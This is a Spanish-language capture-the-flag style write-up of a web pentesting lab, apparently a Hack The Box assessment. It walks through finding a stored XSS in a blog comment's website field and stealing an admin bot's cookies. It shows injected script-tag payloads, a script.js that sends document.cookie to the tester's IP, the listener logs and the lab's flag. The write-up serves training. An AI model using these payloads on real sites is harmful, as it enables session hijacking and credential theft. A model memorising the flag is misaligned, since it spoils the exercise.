Estamos realizando una **tarea de pentesting de aplicaciones web** para una empresa que acaba de lanzar su nuevo `Security Blog`. Como parte de nuestro plan de pentesting de aplicaciones web, llegamos a la fase en la que debemos probar la aplicación en busca de vulnerabilidades de **Cross-Site Scripting (XSS)**.

Inicia el servidor a continuación, asegúrate de estar conectado a la VPN, y accede al directorio `/assessment` en el servidor usando tu navegador:

<img src="/budahacksecurity/uploads/md_images/xss/x.png" style="max-width:100%; border-radius:8px;">

Aplica las habilidades aprendidas en este módulo para lograr lo siguiente:

1. Identificar un campo de entrada de usuario que sea vulnerable a una vulnerabilidad XSS
2. Encontrar un payload XSS funcional que ejecute código JavaScript en el navegador de la víctima
3. Usando técnicas de **Session Hijacking**, intentar robar las cookies de la víctima, las cuales deberían contener la flag

---

## Enumeración y Explotación de XSS (Markdown Mejorado)

Descubrimos un **blog** donde es posible publicar comentarios. La idea era verificar si algún campo del formulario reflejaba contenido sin sanitizar (XSS) y, de ser así, **robar las cookies** cuando un usuario (por ejemplo, un admin/bot) visualizara el comentario.

---

## 1) Preparación: Iniciar un servidor para recibir callbacks

Iniciamos un servidor HTTP simple usando PHP para monitorear las peticiones entrantes de la víctima:

```bash
sudo php -S 0.0.0.0:80
```

---

## 2) Pruebas iniciales de XSS en los campos del formulario

Intentamos inyectar etiquetas `<script>` que cargan diferentes rutas desde nuestra máquina—una por cada campo del formulario (comment, name, email, website).
Esto nos permite identificar **qué campo se renderiza sin filtrado**, ya que veremos la petición `GET` correspondiente en nuestro servidor.

Payloads usados:

```bash
"><script src="http://10.10.14.17/comment"></script>
"><script src="http://10.10.14.17/name"></script>
"><script src="http://10.10.14.17/email"></script>
"><script src="http://10.10.14.17/website"></script>
```

> Nota: la etiqueta de cierre correcta es `</script>` (no `</src>`).
> En algunos casos el navegador puede "recuperarse", pero es buena práctica usar la sintaxis válida.

Durante el envío, notamos errores de validación con el campo **email**, así que usamos una dirección de correo falsa pero válida para evitar romper la validación del formulario.

---

## 3) Confirmación del campo vulnerable

Al revisar los logs del servidor, observamos peticiones realizadas a `/website`, indicando que el contenido del campo **website** fue ejecutado en el navegador (XSS confirmado):

```bash
[Fri Jan 16 20:25:04 2026] PHP 8.4.16 Development Server (http://0.0.0.0:80) started
[Fri Jan 16 20:28:04 2026] 10.129.91.169:35346 Accepted
[Fri Jan 16 20:28:04 2026] 10.129.91.169:35346 [404]: GET /website - No such file or directory
[Fri Jan 16 20:28:04 2026] 10.129.91.169:35346 Closing
[Fri Jan 16 20:28:05 2026] 10.129.91.169:35348 Accepted
[Fri Jan 16 20:28:05 2026] 10.129.91.169:35348 [404]: GET /website - No such file or directory
[Fri Jan 16 20:28:05 2026] 10.129.91.169:35348 Closing
```

El **error 404 es esperado**, ya que el archivo `/website` no existe.
Lo importante es que **la petición ocurrió**, lo que demuestra la ejecución del `<script src=...>` inyectado.

---

## 4) Explotación: Robo de cookies usando JavaScript externo

Para exfiltrar las cookies, creamos un archivo llamado `script.js` en nuestro servidor que contiene un payload simple que envía `document.cookie` como parámetro a una URL que controlamos.

**script.js**

```js
new Image().src = "http://10.10.14.17/index.php?c=" + encodeURIComponent(document.cookie);
```

> `encodeURIComponent()` garantiza que los caracteres especiales no rompan la URL.

---

## 5) Cargando el script malicioso desde el campo vulnerable

A continuación, en el campo vulnerable (**website**), inyectamos:

```bash
"><script src="http://10.10.14.17/script.js"></script>
```

Cuando la víctima (admin/bot) cargó la página que contenía nuestro comentario, el navegador solicitó `script.js`, el cual entonces exfiltró las cookies.

---

## 6) Capturando la flag en los logs del servidor

En nuestro servidor, observamos la carga del script y luego la petición que contenía la cookie/flag:

```bash
[Fri Jan 16 20:32:45 2026] 10.129.91.169:35536 [200]: GET /script.js
[Fri Jan 16 20:32:47 2026] 10.129.91.169:35538 [404]: GET /index.php?c=wordpress_test_cookie=WP%20Cookie%20check;%20wp-settings-time-2=1768613464;%20flag=HTB{cr055_5173_5cr1p71n6_n1nj4} - No such file or directory
```

Nuevamente, **el error 404 no importa**.
El objetivo era **capturar el valor del parámetro `c`** en los logs del servidor, donde obtuvimos exitosamente la cookie y la flag:

```
HTB{cr055_5173_5cr1p71n6_n1nj4}
```

